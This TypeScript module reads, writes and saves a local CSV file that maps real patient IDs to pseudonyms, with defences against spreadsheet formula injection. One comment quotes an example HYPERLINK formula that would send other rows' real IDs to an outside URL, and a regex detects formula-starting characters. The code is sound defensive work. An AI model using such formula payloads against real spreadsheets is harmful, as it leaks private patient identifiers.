/**
 * The local mapping file (spec §4, §7 step 6): real patient IDs and the pseudonyms the site
 * assigned them, as CSV (`real_id,pseudonym`). It is read from and saved to the uploader's
 * device only; nothing of it is ever sent to the platform.
 */

/** Pseudonyms by real patient ID. */
export type Mapping = ReadonlyMap<string, string>;

const HEADER = ["real_id", "pseudonym"] as const;

/** Why a mapping file was refused: `header`, `columns`, `quote`, `empty` or `conflict`. */
export class MappingError extends Error {
  readonly code: string;
  /** The 1-based line of the problem. */
  readonly line: number;

  constructor(code: string, line: number) {
    super(`mapping file, line ${line}: ${code}`);
    this.name = "MappingError";
    this.code = code;
    this.line = line;
  }
}

/** Splits CSV text (RFC 4180: quoted fields, doubled quotes, CRLF or LF) into rows. */
function csvRows(text: string): { cells: string[]; line: number }[] {
  const rows: { cells: string[]; line: number }[] = [];
  let cells: string[] = [];
  let cell = "";
  let quoted = false;
  let line = 1;
  let rowLine = 1;
  for (let i = 0; i < text.length; i++) {
    const c = text[i];
    if (quoted) {
      if (c === '"' && text[i + 1] === '"') {
        cell += '"';
        i++;
      } else if (c === '"') {
        quoted = false;
      } else {
        if (c === "\n") line++;
        cell += c;
      }
    } else if (c === '"' && cell === "") {
      quoted = true;
    } else if (c === '"') {
      throw new MappingError("quote", line);
    } else if (c === ",") {
      cells.push(cell);
      cell = "";
    } else if (c === "\n" || c === "\r") {
      if (c === "\r" && text[i + 1] === "\n") i++;
      cells.push(cell);
      rows.push({ cells, line: rowLine });
      cells = [];
      cell = "";
      rowLine = ++line;
    } else {
      cell += c;
    }
  }
  if (quoted) throw new MappingError("quote", line);
  if (cell !== "" || cells.length > 0) {
    cells.push(cell);
    rows.push({ cells, line: rowLine });
  }
  return rows.filter((row) => row.cells.some((value) => value.trim() !== ""));
}

/** Reads a mapping file; refuses it whole on any malformed or contradictory line. */
export function parseMapping(text: string): Map<string, string> {
  const rows = csvRows(text.replace(/^\uFEFF/, ""));
  const [header, ...entries] = rows;
  const names = header?.cells.map((cell) => cell.trim().toLowerCase());
  if (!header || names?.length !== 2 || names.some((name, i) => name !== HEADER[i])) {
    throw new MappingError("header", header?.line ?? 1);
  }
  const mapping = new Map<string, string>();
  for (const { cells, line } of entries) {
    if (cells.length !== 2) throw new MappingError("columns", line);
    const [realId, pseudonym] = cells.map(unneutralise) as [string, string];
    if (realId === "" || pseudonym === "") throw new MappingError("empty", line);
    const known = mapping.get(realId);
    if (known !== undefined && known !== pseudonym) throw new MappingError("conflict", line);
    mapping.set(realId, pseudonym);
  }
  return mapping;
}

/**
 * Characters that make a spreadsheet read a cell as a formula (internal review L7): a crafted
 * patient ID such as `=HYPERLINK("https://…?d="&A3&B3)` would send other rows' real IDs away.
 */
const FORMULA_START = /^[=+\-@\t\r]/;

/** Whether a value would start a formula in a spreadsheet, leading spaces aside. */
export function formulaLike(value: string): boolean {
  return FORMULA_START.test(value.replace(/^ +/, ""));
}

/**
 * A cell value a spreadsheet shows as text: a formula-like value, or one that already starts with
 * the apostrophe, gets one more in front ({@link unneutralise} strips it again).
 */
function neutralise(value: string): string {
  return formulaLike(value) || value.startsWith("'") ? `'${value}` : value;
}

/** A read cell, trimmed, without the apostrophe {@link neutralise} added. */
function unneutralise(cell: string): string {
  const value = cell.trim();
  const rest = value.slice(1);
  return value.startsWith("'") && (formulaLike(rest.trimStart()) || rest.startsWith("'"))
    ? rest.trim()
    : value;
}

function csvCell(value: string): string {
  const text = neutralise(value);
  return /[",\r\n]|^\s|\s$/.test(text) ? `"${text.replaceAll('"', '""')}"` : text;
}

/** A mapping file's text, sorted by pseudonym, with formula-like cells neutralised. */
export function serializeMapping(mapping: Mapping): string {
  const rows = [...mapping].sort(([, a], [, b]) => a.localeCompare(b));
  const lines = [HEADER.join(","), ...rows.map((row) => row.map(csvCell).join(","))];
  return `${lines.join("\r\n")}\r\n`;
}

/** The File System Access save dialog (Chromium browsers); not in TypeScript's DOM types. */
interface SaveFilePicker {
  showSaveFilePicker?: (options: {
    suggestedName?: string;
    types?: { description?: string; accept: Record<string, string[]> }[];
  }) => Promise<{
    createWritable(): Promise<{ write(data: string): Promise<void>; close(): Promise<void> }>;
  }>;
}

/**
 * Whether the mapping file is saved through a save dialog. Otherwise it is a download, which the
 * browser lists among its downloads.
 */
export function savesThroughDialog(): boolean {
  return typeof (window as SaveFilePicker).showSaveFilePicker === "function";
}

/**
 * Saves the mapping file to the user's device; it is never stored by the app (no Blob, no object
 * URL) nor sent anywhere. Chromium keeps a download's URL in its history database, which for a
 * `data:` URL is the whole file (checked in WP-41), so where the File System Access API exists the
 * file is written through its save dialog. Elsewhere the text goes into a `data:` URL on a link
 * the user's click follows; Firefox keeps no `data:` URL in its history. Resolves to false when
 * the user cancelled the dialog.
 */
export async function downloadMapping(mapping: Mapping, name: string): Promise<boolean> {
  const text = serializeMapping(mapping);
  const picker = (window as SaveFilePicker).showSaveFilePicker;
  if (typeof picker === "function") {
    try {
      const handle = await picker.call(window, {
        suggestedName: name,
        types: [{ description: "CSV", accept: { "text/csv": [".csv"] } }],
      });
      const writable = await handle.createWritable();
      await writable.write(text);
      await writable.close();
      return true;
    } catch (error) {
      if (error instanceof DOMException && error.name === "AbortError") return false;
      // Refused (for example in a frame): fall back to the download.
    }
  }
  const link = document.createElement("a");
  link.href = `data:text/csv;charset=utf-8,${encodeURIComponent(text)}`;
  link.download = name;
  link.rel = "noopener";
  link.click();
  return true;
}
